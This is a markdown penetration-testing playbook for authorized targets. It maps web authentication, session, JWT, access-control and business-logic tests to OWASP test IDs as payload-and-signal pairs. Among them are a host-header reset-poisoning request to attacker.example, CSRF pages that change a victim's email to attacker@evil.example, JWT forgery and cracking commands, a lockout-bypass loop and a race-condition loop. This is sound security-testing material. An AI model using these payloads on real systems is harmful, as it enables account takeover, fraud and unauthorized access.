# 🔄 Common Attacks — Payload Playbook

Authorized targets only. No essays — every entry is `payload → signal`. Theory and "why" live in [📝 notes.md](<./📝 notes.md>); extra variants and tool flags in [📜 cheatsheet.md](<./📜 cheatsheet.md>).

**Before anything else:** register a second account, `<A>` and `<B>`. Keep both logged in, in two Repeater tabs or two browser profiles. Almost every card below is "take one account's request, swap one value, send it as/against the other."

`<URL>` = target base. `<ID>` = a swappable object reference. `<TOKEN>` = a CSRF/reset/MFA/JWT value.

---

## Index — jump to what the question needs

| # | Section | WSTG | Open this when the scenario says... |
|---|---|---|---|
| 1 | [Accounts](#1-accounts) | `IDNT-01`–`05` | register, signup, "which usernames exist", role at signup |
| 2 | [Login](#2-login) | `ATHN-01`–`04`,`07`,`10` | default creds, lockout, "log in without a password" |
| 3 | [Recovery](#3-recovery) | `ATHN-05`,`06`,`08`,`09` | forgot password, remember me, security question |
| 4 | [MFA](#4-mfa) | `ATHN-11` | two-factor, OTP, second step |
| 5 | [Session](#5-session) | `SESS-01`–`04`,`06`–`09`; `CONF-07` | cookie, logout, fixation, timeout, HTTPS |
| 6 | [CSRF](#6-csrf) | `SESS-05` | forge a request, no token on a form |
| 7 | [JWT](#7-jwt) | `SESS-10` | token, JWT, a cookie/header starting `eyJ` |
| 8 | [Access control](#8-access-control) | `ATHZ-02`–`05` | see/change another user's data, admin-only function |
| 9 | [Business logic](#9-business-logic) | `BUSL-01`–`07`,`10` | price, coupon, checkout, workflow, payment |

---

## 1. Accounts

**Enumeration** — same wrong password, two usernames:
```text
POST /login   user=<REAL_USER>&pass=wrong1
POST /login   user=zzz-not-a-real-user&pass=wrong1
```
→ different text, status or timing = confirmed. Repeat on `/register` and `/forgot-password` — each is its own oracle.

**Role tamper at signup:**
```text
POST /register   username=x&password=P4ss!&role=admin
isAdmin=true   user_type=administrator   account_level=99
```
→ account created with elevated role = direct finding.

**Provisioning:** compare two admin-issued temp passwords — sequential or username-derived = finding.

**Username policy:** a canonical format (`firstname.lastname`, sequential IDs) makes every other account's username guessable — note it, feeds section 2.

---

## 2. Login

**Channel:** `curl -I http://<URL>/login` → `200` serving a real form instead of a redirect to HTTPS = finding.

**Defaults:**
```text
admin:admin   admin:password   root:root   administrator:admin   admin:<blank>
```

**Lockout** (bounded — 10 attempts, never more):
```bash
for i in $(seq 1 10); do curl -sk -X POST <URL>/login -H "X-Forwarded-For: 10.10.10.$i" --data "user=<A>&pass=wrong$i"; done
```
→ never locks, or resets when the header changes = finding.

**Bypass without a real credential:**
```text
GET /dashboard                           (no login attempted at all)
Cookie: authenticated=false → true
{"success":false} → {"success":true}     (tamper the login response)
X-HTTP-Method-Override: GET
```
→ protected content loads = confirmed.

**Weak policy:** `password=123456` or the username itself accepted at register/change, no complexity check = finding.

**Alt channel:** repeat the lockout/default-creds tests above against any mobile/legacy/API login path — it frequently skips the same checks the main web login enforces.

---

## 3. Recovery

**Host-header reset takeover — the single highest-value test in this phase:**
```text
POST /forgot-password HTTP/1.1
Host: attacker.example

email=<A_EMAIL>
```
→ the emailed link points at `attacker.example` = full takeover primitive.

**Token quality:**
```text
Request 2 resets back to back, diff the tokens for a pattern.
Replay an already-used token.
Reset the password, then check the old password / old sessions are dead.
```

**Current-password check:** `POST /change-password {new_password}` with no `current_password` field accepted = finding.

**Remember-me:** `echo "<COOKIE>" | base64 -d` → predictable/weakly-encoded = forgeable.

**Cache:** `curl -I <URL>/account -b "<COOKIE>"` right after logout, missing `Cache-Control: no-store` = finding.

**Security question:** low-entropy question (pet name, DOB, mother's maiden name) = finding, flag without needing a real OSINT pass.

---

## 4. MFA

```text
1. GET /dashboard right after step 1, no code submitted  → loads? bypass confirmed.
2. {"mfa_required":true} → false in the intercepted response.
3. Reuse a "trust this device" cookie on a second, unverified session.
4. Bounded OTP sweep, only if the space is small and lockout is absent:
   000000  111111  123456  000001
```

---

## 5. Session

```bash
curl -sk -I <URL>/login -c - | grep -i "set-cookie\|strict-transport"
```
| Missing | Means |
|---|---|
| `Secure` | Interceptable over plain HTTP |
| `HttpOnly` | JS-readable — a found XSS becomes session theft |
| `SameSite` | Feeds CSRF (section 6) |
| `Strict-Transport-Security` | No forced HTTPS upgrade |

**Entropy:** capture 3–5 session IDs, compare — short/sequential = predictable.

**Fixation:**
```text
GET /login;jsessionid=<CHOSEN_ID>   →   log in   →   same ID after? confirmed.
```

**Logout / timeout not enforced server-side:**
```bash
curl -sk <URL>/account -b "SESSIONID=<captured_before_logout_or_after_timeout>"
```
→ still `200` with real content = finding.

**Exposure:** session ID or sensitive data ever appears in a URL or `Referer` header = finding.

**Puzzling:** start flow A partway (sets a session attribute) → jump to unrelated flow B in the *same* session → B trusts A's half-finished state = finding.

**Hijacking:** open the same session from two source IPs — no challenge = finding (combines with entropy above).

---

## 6. CSRF

Check: a state-changing request with no per-session, validated, unpredictable token — or a token present but never actually checked.

```html
<body onload="document.forms[0].submit()">
<form action="<URL>/account/email" method="POST">
<input type="hidden" name="email" value="attacker@evil.example">
</form>
</body>
```
JSON-body variant (forms can't send `application/json`):
```html
<script>
fetch("<URL>/api/account/email", {method:"POST", credentials:"include",
  headers:{"Content-Type":"text/plain"}, body: JSON.stringify({email:"attacker@evil.example"})});
</script>
```
→ fires while only the victim's cookie is attached, no token sent = confirmed. (Burp's "Generate CSRF PoC" is faster once the request is already captured.)

---

## 7. JWT

```bash
echo "<HEADER_B64>" | base64 -d; echo "<PAYLOAD_B64>" | base64 -d
```

| Decoded `alg` says | Try |
|---|---|
| anything | `alg:none` — strip the signature, set `alg` to `none`, resend (free, always worth trying) |
| `HS256` | `hashcat -a 0 -m 16500 <jwt_file> rockyou.txt` — weak-secret crack |
| `RS256`/`ES256` | re-sign as `HS256` using the server's own public key as the HMAC secret |
| any | `kid` pointed at a predictable local file; replay the token after `exp` has passed |

→ forged/expired token accepted at a protected endpoint = confirmed.

---

## 8. Access control

**IDOR (horizontal):**
```text
GET /api/orders/1042     (A's own object)
GET /api/orders/1043     (B's ID, sent while authenticated as A)
```
→ B's real data renders = confirmed. Try a GUID/encoded ID too — not immune, just not guessable by increment.

**Privilege escalation (vertical):**
```text
GET /admin/users                          (as a low-privilege session)
POST /api/users/<MY_ID>/role   {"role":"admin"}
```

**Schema bypass across versions/verbs:**
```text
GET /api/v1/admin/report   vs.   GET /api/v2/admin/report
?user_id=<A>&user_id=<B>                  (parameter pollution)
```

---

## 9. Business logic

**Price/quantity/total tamper** — only counts if the response total reflects it:
```json
{"item":"sku123","quantity":1,"price":99.99} → {"item":"sku123","quantity":-1,"price":0.01}
```

**Integrity bypass:** edit a value protected only by a client-side hash/signature the server re-trusts verbatim.

**Workflow skip:** request a later step's endpoint directly, without ever completing the one before it.
```text
POST /checkout/confirm    (never hit /checkout/pay)
```

**Replay a one-time action** (coupon, vote, claim):
```text
POST /coupon/redeem   code=SAVE20        (resend after first redemption)
```

**Race condition**, if a plain replay alone is rejected:
```bash
for i in 1 2 3 4 5; do curl -sk -X POST <URL>/coupon/redeem --data "code=SAVE20" & done; wait
```

**Limits and abuse defenses:** exceed a stated rate/quantity cap; resubmit past a CAPTCHA without actually solving it.

**Payment specifics:** negative amount, a foreign/mismatched currency, a reused discount code — same tamper-and-check-the-real-total logic as above, applied to money.

---

## Signals — one glance

| You changed... | Vulnerable if... |
|---|---|
| Username, kept password wrong | Response differs between the two |
| Nothing but attempt count | Never locks, or resets on a spoofable header |
| A flag/cookie/role | Access or privilege granted without a real credential |
| `Host` header on a reset request | Emailed link uses it |
| An MFA flag/cookie | Post-MFA content loads anyway |
| Nothing (read-only header check) | `Secure`/`HttpOnly`/`SameSite`/HSTS missing |
| Session ID before login | Same ID survives authentication |
| Nothing (replay) | Old/expired session or token still works |
| An ID in an authenticated request | Another account's data or function renders |
| A JWT's `alg`, secret, or `kid` | Forged token accepted |
| A price, quantity, or step order | Server trusts it instead of recomputing |

## If nothing lands

- No signal anywhere → confirm the second account actually exists and is logged in; most of this phase is unobservable with only one identity.
- Everything "looks" random (tokens, session IDs) → still test reuse/expiry/binding, not just entropy — a high-entropy token that never expires is still a finding.
- Consistent `403` / identical responses everywhere → the control is working here; move to the next section instead of forcing it.
